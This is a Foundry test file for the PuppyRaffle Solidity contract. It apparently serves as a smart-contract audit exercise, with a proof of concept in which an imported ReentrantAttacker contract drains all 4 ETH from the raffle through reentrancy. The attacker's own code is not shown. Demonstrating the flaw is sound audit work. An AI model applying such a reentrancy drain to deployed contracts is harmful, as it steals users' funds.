// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";
import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

contract TestReentrantAttack is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address playerOne = address(1);
    address playerTwo = address(2);
    address playerThree = address(3);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    ReentrantAttacker reentrantAttacker;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );

        reentrantAttacker = new ReentrantAttacker(
            address(puppyRaffle)
        );
    }

    function test_reentrant_attack() public {
        // Set up raffle with 3 players (3 ETH)
        address[] memory players = new address[](3);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        puppyRaffle.enterRaffle{value: entranceFee * 3}(players);
        assertEq(address(puppyRaffle).balance, entranceFee * 3);

        // Fund attacker contract (1 ETH)
        reentrantAttacker.fundAttacker{value: entranceFee}();
        assertEq(address(reentrantAttacker).balance, entranceFee);

        // Add contract as player in raffle (4 ETH in raffle)
        reentrantAttacker.becomePlayer();
        assertEq(address(puppyRaffle).balance, entranceFee * 4);

        // Attack raffle and assert that attacker drained raffle
        reentrantAttacker.attack();
        assertEq(address(puppyRaffle).balance, 0);
        assertEq(address(reentrantAttacker).balance, entranceFee * 4);
    }
}
